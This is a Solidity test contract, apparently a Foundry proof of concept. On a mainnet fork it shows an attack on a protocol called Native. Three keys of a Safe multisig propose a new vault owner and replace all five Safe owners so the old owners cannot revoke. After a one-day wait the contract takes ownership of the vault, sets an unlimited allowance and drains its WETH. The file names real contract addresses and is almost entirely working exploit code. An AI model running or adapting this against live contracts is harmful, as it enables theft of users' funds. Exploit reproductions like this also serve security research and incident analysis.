// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Native's Safe: whoever holds three of its keys orders a new owner for the vault and replaces all five Safe owners at once, so the old owners can't revoke. Mainnet fork, block 26,740,000.
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function warp(uint256) external; }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function approveHash(bytes32) external; function isOwner(address) external view returns (bool);
    function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32);
    function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
interface Ctl { function lastOperationId() external view returns (uint256); }
interface Own { function owner() external view returns (address); function acceptOwnership() external; }
interface T { function balanceOf(address) external view returns (uint256); function transferFrom(address, address, uint256) external returns (bool); }
contract Native {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log(string s); event log_named_uint(string k, uint256 v); event log_named_string(string k, string v);
    Safe constant S = Safe(0x83fc28e6962E41e38F7854308eFF827E3f6b906B); address constant C = 0x9b9Dc7c56e18cfdA57D402CA7Ded491b1544DC56; address constant V = 0xe3D41d19564922C9952f692C5Dd0563030f5f2EF; address constant ME = address(0xC0FFEE77); address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    function sgs(address[] memory p) internal pure returns (bytes memory g) { for (uint256 i; i < p.length; i++) for (uint256 j = i + 1; j < p.length; j++) if (p[j] < p[i]) (p[i], p[j]) = (p[j], p[i]); for (uint256 i; i < p.length; i++) g = abi.encodePacked(g, uint256(uint160(p[i])), uint256(0), uint8(1)); }
    function three(address[] memory o) internal pure returns (address[] memory p) { p = new address[](3); for (uint256 i; i < 3; i++) p[i] = o[i]; }
    function run(address[] memory p, address to, bytes memory d) internal returns (bool ok) { bytes32 h = S.getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), S.nonce()); for (uint256 i; i < p.length; i++) { vm.prank(p[i]); try S.approveHash(h) {} catch Error(string memory e) { emit log_named_string("   an approval is refused", e); } } vm.prank(ME); try S.execTransaction(to, 0, d, 0, 0, 0, 0, address(0), payable(address(0)), sgs(p)) returns (bool r) { ok = r; } catch Error(string memory e) { emit log_named_string("   the Safe refuses", e); } }
    function test_native() public {
        vm.createSelectFork(vm.envString("RPC"), 26740000); address[] memory o = S.getOwners(); address[] memory old = three(o);
        require(run(old, C, abi.encodeWithSignature("propose(uint8,bytes)", uint8(9), abi.encode(ME))), "propose"); uint256 id = Ctl(C).lastOperationId(); emit log("three forged keys order a new owner for the vault");
        address[] memory sig = old; address[] memory mine = new address[](5);
        for (uint256 i; i < 5; i++) mine[i] = address(uint160(0xA77B0 + i));
        // the list runs from the newest owner down; each swap keeps the place, so the one before is the sentinel or the new owner just put in. Three valid approvers each time: new owners first, then the old ones still there.
        for (uint256 i; i < 5; i++) { address[] memory now_ = S.getOwners(); address prev = address(1); for (uint256 k; k < 5; k++) { if (now_[k] == o[i]) break; prev = now_[k]; } sig = three(now_); require(run(sig, address(S), abi.encodeWithSignature("swapOwner(address,address,address)", prev, o[i], mine[i])), "swap"); }
        for (uint256 i; i < 5; i++) require(!S.isOwner(o[i]) && S.isOwner(mine[i]), "owners"); emit log("with the same three keys he replaces all five owners, with no wait");
        emit log("three old owners try to revoke:"); require(!run(old, C, abi.encodeWithSignature("revoke(uint256)", id)), "revoked");
        vm.warp(block.timestamp + 86405); require(run(three(S.getOwners()), C, abi.encodeWithSignature("execute(uint256)", id)), "execute"); vm.prank(ME); Own(V).acceptOwnership(); require(Own(V).owner() == ME); emit log("a day later the order runs, and he owns the vault");
        uint256 q = T(WETH).balanceOf(V); (address a, uint256 b) = (WETH, type(uint200).max); A[] memory l = new A[](1); l[0] = A(a, b); vm.prank(ME); (bool ok,) = V.call(abi.encodeWithSignature("setAllowance((address,uint256)[],address)", l, ME)); require(ok, "allow"); vm.prank(ME); T(WETH).transferFrom(V, ME, q); emit log_named_uint("WETH held before", q); emit log_named_uint("WETH left", T(WETH).balanceOf(V)); emit log_named_uint("WETH he got", T(WETH).balanceOf(ME));
    }
    struct A { address t; uint256 q; }
}
